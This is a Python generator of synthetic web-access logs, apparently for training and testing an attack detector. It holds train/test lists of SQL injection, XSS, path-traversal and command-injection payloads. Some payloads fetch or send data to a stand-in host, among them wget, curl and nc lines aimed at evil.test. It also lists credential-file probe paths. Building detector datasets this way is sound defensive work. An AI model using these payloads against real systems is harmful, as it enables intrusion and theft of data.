"""Labelled synthetic web traffic for training and testing.

The benign side is made hard on purpose: names with apostrophes, searches that contain SQL and
HTML words, people who mistype passwords, busy API clients and search engine crawlers. Attack
payloads are split into a TRAIN and a TEST list, so a score on test traffic is never a score
on payloads the model has already seen.

Both sides also share everything that is not the attack itself: the same endpoints, the same
extra parameters and the same ways of encoding a space. Otherwise the model learns to spot the
generator's habits instead of attacks, scores well here and fails on real logs.
"""

from __future__ import annotations

import base64
import random
from collections.abc import Sequence
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta
from typing import Literal
from urllib.parse import quote, quote_plus

from chainsentry.parser import LogEvent, parse_line

BENIGN = "benign"
ATTACKS = ("sqli", "xss", "path_traversal", "command_injection", "scanner", "brute_force")
Split = Literal["train", "test"]


@dataclass(frozen=True, slots=True)
class Sample:
    event: LogEvent
    label: str


_BROWSERS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/141.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/18.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:143.0) Gecko/20100101 Firefox/143.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like "
    "Gecko) Version/18.5 Mobile/15E148 Safari/604.1",
)
_BOT = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
_CLIENTS = ("okhttp/4.12.0", "python-requests/2.32.3", "curl/8.9.1", "PostmanRuntime/7.43.0")

_PAGES = (
    "/", "/about", "/contact", "/products", "/blog", "/pricing", "/faq", "/cart", "/account",
    "/blog/2026/11/zero-trust-basics", "/products/category/network", "/docs/getting-started",
    "/docs/api/v2/authentication", "/careers", "/terms", "/downloads/user-guide.pdf",
)  # fmt: skip
_ASSETS = (
    "/static/app.3f9a1c.js", "/static/main.css", "/img/logo.svg", "/img/hero@2x.webp",
    "/favicon.ico", "/fonts/inter.woff2", "/static/vendor.8812ab.js",
)  # fmt: skip
_SEARCHES = {
    "train": (
        "wireless mouse", "O'Reilly security books", "select a plan from the list",
        "c++ <vector> tutorial", "union jobs in lahore", "rock & roll t-shirt", "drop shoulder top",
        "price < 5000", "how to order by phone", "l'oreal shampoo", "R&D manager", "script writing",
        "usb-c 100W; braided", "table and chair set", "50% off", 'monitor 27" 4k', "cat food",
    ),
    "test": (
        "D'Angelo vinyl", "select shoes from new arrivals", "java <T> generics",
        "student union card", "salt & pepper", "drop table lamp", "laptop > 16gb",
        "insert for gucci shoes", "levi's 501", "alert system for home", 'tv 55" oled',
        "image editing on windows", "sleep mask; silk", "cat bed", "order by friday 13",
    ),
}  # fmt: skip

# Pages that take user input, used by visitors and attackers alike.
_INPUTS = {
    "text": ("/search?q=", "/contact?name=", "/profile?bio=", "/blog?tag=", "/item?name="),
    "id": ("/products?id=", "/blog?id=", "/item?id="),
    "file": ("/download?file=", "/view?page=", "/get?file=", "/static/"),
    "host": ("/tools/ping?host=", "/api/v2/dns?name=", "/tools/whois?q="),
}
_NORMAL_IDS = ("48213", "7", "sku-9931-b", "a4f0c2", "2026-11-04")
_NORMAL_FILES = ("user-guide.pdf", "reports/2026/q3.pdf", "price list.xlsx", "img/hero@2x.webp")
_NORMAL_HOSTS = ("example.test", "192.0.2.44", "mail.example.test", "2001:db8::1")
_EXTRAS = ("page=2", "sort=price", "lang=en", "utm_source=news", "ref=home", "limit=50")

_PAYLOADS: dict[str, dict[str, tuple[str, ...]]] = {
    "sqli": {
        "train": (
            "1' OR '1'='1", "1 OR 1=1--", "' UNION SELECT username,password FROM users--",
            "1 UNION ALL SELECT NULL,NULL,NULL--", "1' AND SLEEP(5)--", "admin'--",
            "1; DROP TABLE users--", "1' ORDER BY 10--", "-1 UNION SELECT 1,@@version",
            "1 AND (SELECT COUNT(*) FROM information_schema.tables)>0", "') OR ('a'='a",
        ),
        "test": (
            "7/**/UnIoN/**/SeLeCt/**/table_name,2/**/FrOm/**/information_schema.tables",
            "x' OR 2>1#", "5; WAITFOR DELAY '0:0:5'--",
            "3' AND extractvalue(1,concat(0x7e,user()))--",
            "9 or pg_sleep(4)", "' || (SELECT pwd FROM members LIMIT 1) || '", "2' ORDER BY 7#",
        ),
    },
    "xss": {
        "train": (
            "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
            "\"><script>alert(document.cookie)</script>", "javascript:alert(1)",
            "<body onload=alert('x')>", "<iframe src=javascript:alert(1)>",
        ),
        "test": (
            "<details open ontoggle=confirm(1)>", "'-alert`1`-'",
            "<ScRiPt>eval(atob('YQ=='))</ScRiPt>",
            "<video><source onerror=prompt(1)>", "<svg/onload=document.location='//e.test'>",
        ),
    },
    "path_traversal": {
        "train": (
            "../../../../etc/passwd", "../../../etc/shadow", "..\\..\\..\\windows\\win.ini",
            "/etc/passwd", "php://filter/convert.base64-encode/resource=index.php",
            "../../../../var/log/auth.log",
        ),
        "test": (
            "....//....//....//etc/hosts", "/proc/self/environ", "..;/..;/manager/config.xml",
            "file:///etc/hosts", "..\\..\\boot.ini",
        ),
    },
    "command_injection": {
        "train": (
            "127.0.0.1;id", "127.0.0.1 && whoami", "8.8.8.8|cat /etc/passwd", "$(uname -a)",
            "`id`", "x;wget http://evil.test/a.sh", "127.0.0.1 & ping -c 5 evil.test",
        ),
        "test": (
            "1.1.1.1;cat${IFS}/etc/hostname", "a||curl http://evil.test/$(whoami)",
            "x|nc evil.test 4444",
            "host;/bin/sh -c id", "y && python3 -c 'print(1)'",
        ),
    },
}  # fmt: skip

_PROBES = {
    "train": (
        "/.env", "/.git/config", "/wp-login.php", "/wp-admin/", "/phpmyadmin/", "/backup.zip",
        "/admin", "/config.php.bak", "/server-status", "/xmlrpc.php", "/phpinfo.php", "/old/",
        "/test/", "/db.sql", "/cgi-bin/test.cgi", "/api/swagger.json", "/.DS_Store",
    ),
    "test": (
        "/.aws/credentials", "/.svn/entries", "/wp-config.php.old", "/solr/admin", "/actuator/env",
        "/manager/html", "/jenkins/login", "/site.tar.gz", "/console/", "/.ssh/id_rsa", "/dump.sql",
        "/api/v1/debug", "/private/", "/_profiler/", "/vendor/phpunit/", "/graphql", "/.htpasswd",
    ),
}  # fmt: skip
_TOOL_AGENTS = {
    "train": ("sqlmap/1.8", "Nikto/2.5.0", "gobuster/3.6"),
    "test": ("Fuzz Faster U Fool v2.1.0", "Mozilla/5.0 zgrab/0.x", "Nuclei - Open-source"),
}


class TrafficGenerator:
    """Produces the same traffic for the same seed."""

    def __init__(self, seed: int = 0, split: Split = "train", start: datetime | None = None):
        self._rng = random.Random(seed)
        self._split = split
        self._start = start or datetime(2026, 12, 1, 8, 0, tzinfo=UTC)

    def generate(
        self, sessions: int = 800, attacks: int = 120, families: Sequence[str] = ATTACKS
    ) -> list[Sample]:
        """Mix benign visitor sessions with attack campaigns, sorted by time."""
        hours = max(sessions / 100, 1)
        samples: list[Sample] = []
        for _ in range(sessions):
            samples += self._visitor(self._moment(hours))
        for i in range(attacks):
            family = families[i % len(families)]
            samples += getattr(self, f"_{family}")(self._moment(hours))
        samples.sort(key=lambda s: s.event.time)
        return samples

    # --- helpers ---

    def _moment(self, hours: float) -> datetime:
        return self._start + timedelta(seconds=self._rng.uniform(0, hours * 3600))

    def _ip(self, attacker: bool = False) -> str:
        # Documentation ranges (RFC 5737), so the generated logs never name a real host.
        net = "203.0.113" if attacker else self._rng.choice(("192.0.2", "198.51.100"))
        return f"{net}.{self._rng.randint(1, 254)}"

    def _line(
        self, label: str, ip: str, when: datetime, target: str, status: int, agent: str,
        method: str = "GET", size: int | None = None,
    ) -> Sample:  # fmt: skip
        size = self._rng.randint(180, 60_000) if size is None else size
        safe = target.replace("\\", "\\x5C").replace('"', "\\x22").replace(" ", "%20")
        raw = (
            f"{ip} - - [{when:%d/%b/%Y:%H:%M:%S %z}] "
            f'"{method} {safe} HTTP/1.1" {status} {size} "-" "{agent}"'
        )
        event = parse_line(raw)
        if event is None:  # pragma: no cover - would be a bug in this generator
            raise ValueError(f"generated an invalid log line: {raw}")
        return Sample(event, label)

    def _encode(self, value: str) -> str:
        """Encode like a browser form, like a link, or the way many scripts do."""
        style = self._rng.choice(("form", "strict", "loose"))
        if style == "form":
            return quote_plus(value)
        return quote(value, safe="" if style == "strict" else "/()'=:;,@")

    def _extras(self) -> str:
        chosen = self._rng.sample(_EXTRAS, self._rng.choice((0, 0, 1, 2, 3)))
        return "".join(f"&{extra}" for extra in chosen)

    # --- benign traffic ---

    def _visitor(self, t: datetime) -> list[Sample]:
        kind = self._rng.choices(
            ("browse", "search", "forms", "login", "api", "crawler", "monitor"),
            (34, 24, 12, 14, 9, 4, 3),
        )[0]
        ip, rng = self._ip(), self._rng
        agent = rng.choice(_BROWSERS)
        out: list[Sample] = []

        def add(target: str, status: int = 200, method: str = "GET", gap: float = 6.0) -> None:
            nonlocal t
            size = rng.randint(120, 900) if status >= 400 or status in (204, 304) else None
            out.append(self._line(BENIGN, ip, t, target, status, agent, method, size))
            t += timedelta(seconds=rng.expovariate(1 / gap))

        if kind in ("browse", "search"):
            # Some searches start from a link or bookmark, with no page view before them.
            for _ in range(rng.randint(0 if kind == "search" else 2, 9)):
                add(rng.choice(_PAGES), rng.choices((200, 304, 404), (90, 7, 3))[0])
                for _ in range(rng.randint(0, 4)):
                    add(rng.choice(_ASSETS), rng.choice((200, 200, 304)), gap=0.3)
        if kind == "search":
            for _ in range(rng.randint(1, 6)):
                term = self._encode(rng.choice(_SEARCHES[self._split]))
                target = rng.choice(_INPUTS["text"]) + term + self._extras()
                add(target, rng.choices((200, 404, 500), (95, 3, 2))[0])
        elif kind == "forms":
            for _ in range(rng.randint(1, 8)):
                where, values = rng.choice((
                    ("id", _NORMAL_IDS), ("file", _NORMAL_FILES), ("host", _NORMAL_HOSTS),
                ))  # fmt: skip
                target = rng.choice(_INPUTS[where]) + self._encode(rng.choice(values))
                if "?" in target:
                    target += self._extras()
                add(target, rng.choices((200, 400, 403, 404), (90, 3, 2, 5))[0])
        elif kind == "login":
            add("/login")
            for _ in range(rng.choices((0, 1, 2, 3), (70, 18, 8, 4))[0]):
                add("/login", 401, "POST", gap=9)
            add("/login", 302, "POST")
            token = base64.urlsafe_b64encode(rng.randbytes(rng.randint(24, 90))).decode()
            add(f"/auth/callback?code={quote(token)}&state={rng.getrandbits(64):x}")
            add("/account")
        elif kind == "api":
            agent = rng.choice(_CLIENTS)
            for _ in range(rng.randint(15, 70)):
                item = rng.randint(1, 9999)
                target = rng.choice((
                    f"/api/v2/orders/{item}", f"/api/v2/products?limit=50&offset={item}",
                    "/api/v2/orders?from=2026-01-01&to=2026-12-31&status=open,paid",
                    f"/api/v2/users/{rng.getrandbits(128):032x}",
                ))  # fmt: skip
                status = rng.choices((200, 201, 204, 404, 429, 500), (86, 5, 4, 3, 1, 1))[0]
                add(target, status, rng.choice(("GET", "GET", "POST", "PUT")), gap=1.2)
        elif kind == "crawler":
            agent = _BOT
            for _ in range(rng.randint(15, 45)):
                add(
                    rng.choice(
                        (*_PAGES, "/robots.txt", "/sitemap.xml", f"/p/{rng.randint(1, 900)}")
                    ),
                    rng.choices((200, 301, 404), (84, 8, 8))[0],
                    gap=2.5,
                )
        elif kind == "monitor":
            agent = "UptimeRobot/2.0"
            for _ in range(rng.randint(5, 20)):
                add("/healthz", 200, "HEAD", gap=30)
        return out

    # --- attacks ---

    def _inject(self, family: str, t: datetime, inputs: Sequence[str]) -> list[Sample]:
        rng, ip, out = self._rng, self._ip(attacker=True), []
        # Two in three attackers hide behind a normal browser user agent.
        disguised = rng.random() < 0.67
        agent = rng.choice(_BROWSERS if disguised else _TOOL_AGENTS[self._split])
        if rng.random() < 0.5:  # look around first, like a visitor would
            for _ in range(rng.randint(1, 6)):
                out.append(self._line(BENIGN, ip, t, rng.choice(_PAGES), 200, agent))
                t += timedelta(seconds=rng.expovariate(1 / 5))
        for _ in range(rng.randint(3, 14)):
            value = self._encode(rng.choice(_PAYLOADS[family][self._split]))
            if rng.random() < 0.2:
                value = quote(value)  # double encoding, a common filter bypass
            target = rng.choice(inputs) + value
            if "?" in target:
                target += self._extras()
            status = rng.choices((200, 400, 403, 404, 500), (50, 14, 14, 8, 14))[0]
            out.append(self._line(family, ip, t, target, status, agent))
            t += timedelta(seconds=rng.expovariate(1 / 4))
        return out

    def _sqli(self, t: datetime) -> list[Sample]:
        return self._inject("sqli", t, (*_INPUTS["id"], *_INPUTS["text"]))

    def _xss(self, t: datetime) -> list[Sample]:
        return self._inject("xss", t, _INPUTS["text"])

    def _path_traversal(self, t: datetime) -> list[Sample]:
        return self._inject("path_traversal", t, _INPUTS["file"])

    def _command_injection(self, t: datetime) -> list[Sample]:
        return self._inject("command_injection", t, _INPUTS["host"])

    def _scanner(self, t: datetime) -> list[Sample]:
        rng, ip, out = self._rng, self._ip(attacker=True), []
        agent = rng.choice((*_BROWSERS, *_TOOL_AGENTS[self._split]))
        for path in rng.choices(_PROBES[self._split], k=rng.randint(20, 60)):
            status = rng.choices((404, 403, 200, 301), (86, 9, 2, 3))[0]
            out.append(
                self._line("scanner", ip, t, path, status, agent, size=rng.randint(120, 900))
            )
            t += timedelta(seconds=rng.expovariate(1 / 0.6))
        return out

    def _brute_force(self, t: datetime) -> list[Sample]:
        rng, ip, out = self._rng, self._ip(attacker=True), []
        agent = rng.choice((*_BROWSERS, *_CLIENTS))
        path = rng.choice(("/login", "/api/v2/token", "/admin/login"))
        for _ in range(rng.randint(25, 90)):
            status = rng.choices((401, 403, 302), (95, 4, 1))[0]
            size = rng.randint(120, 900)
            out.append(self._line("brute_force", ip, t, path, status, agent, "POST", size))
            t += timedelta(seconds=rng.expovariate(1 / 1.2))
        return out
